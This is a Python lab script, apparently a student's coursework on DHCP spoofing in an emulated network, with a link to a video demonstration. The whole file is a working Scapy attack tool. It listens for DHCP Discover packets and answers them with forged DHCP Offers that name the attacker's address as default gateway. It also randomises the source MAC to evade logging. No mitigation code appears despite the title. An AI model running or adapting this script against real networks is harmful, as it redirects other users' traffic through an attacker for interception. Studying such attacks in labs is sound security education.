Demostracion de youtube: https://youtu.be/Oe8APzvMiU8?feature=shared

#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Laboratorio 1: Ataque y Mitigación de DHCP Spoofing (Entorno Emulado)
Estudiante: Emely Ventura
Matrícula: 20241140
Asignación: Práctica Individual
Fecha: 2 de junio de 2026
"""

from scapy.all import sniff, Ether, IP, UDP, BOOTP, DHCP, sendp, RandMAC

# Configuración de red basada en la matrícula 2024-1140
ATTACKER_IP = "24.11.40.10"
FAKE_GATEWAY = "24.11.40.10"
NETMASK = "255.255.255.0"
INTERFACE = "eth1"

print("=====================================================")
print("   DHCP Spoofing Script - Emely Ventura (20241140)   ")
print("=====================================================")
print(f"[*] Configuración cargada. IP Atacante/Falso Gateway: {FAKE_GATEWAY}")
print(f"[*] Escuchando peticiones DHCP Discover de forma nativa en {INTERFACE}...")

def handle_dhcp(pkt):
    # Lógica de filtrado manual en Capa 2/3 para evitar dependencias de libpcap en el kernel
    if pkt.haslayer(DHCP) and pkt.haslayer(UDP):
        # Verificar puertos estándar de negociación DHCP (Servidor 67 / Cliente 68)
        if pkt[UDP].dport == 67 or pkt[UDP].sport == 67:
            # Validar que el tipo de mensaje sea un DHCP DISCOVER (Valor 1)
            if pkt[DHCP].options[0][1] == 1:
                client_mac = pkt[Ether].src
                transaction_id = pkt[BOOTP].xid
                
                print(f"\n[!] ALERTA: Detectado DHCP Discover de la MAC: {client_mac}")
                print(f"[*] ID de Transacción interceptado: {hex(transaction_id)}")
                
                # Construcción milimétrica de la trama maliciosa DHCP OFFER
                # Se genera una dirección MAC de origen aleatoria para evadir registros básicos
                offer_packet = Ether(dst=client_mac, src=RandMAC()) / \
                               IP(src=ATTACKER_IP, dst="255.255.255.255") / \
                               UDP(sport=67, dport=68) / \
                               BOOTP(op=2, 
                                     yiaddr="24.11.40.50", 
                                     siaddr=ATTACKER_IP, 
                                     xid=transaction_id, 
                                     chaddr=pkt[BOOTP].chaddr) / \
                               DHCP(options=[("message-type", "offer"),
                                             ("server_id", ATTACKER_IP),
                                             ("subnet_mask", NETMASK),
                                             ("router", FAKE_GATEWAY), # Envenenamiento de la puerta de enlace por defecto
                                             ("end")])
                
                # Inyección directa de la trama en la Capa de Enlace de Datos
                sendp(offer_packet, iface=INTERFACE, verbose=False)
                print(f"[+] ÉXITO: DHCP Offer falso enviado más rápido que el servidor legítimo.")
                print(f"[+] Parámetros inyectados -> IP asignada: 24.11.40.50 | Gateway: {FAKE_GATEWAY}")

# Bucle principal de sniffing nativo en modo promiscuo offline
try:
    sniff(prn=handle_dhcp, iface=INTERFACE, store=0)
except KeyboardInterrupt:
    print("\n[-] Script detenido por el usuario. Finalizando escucha de red.")
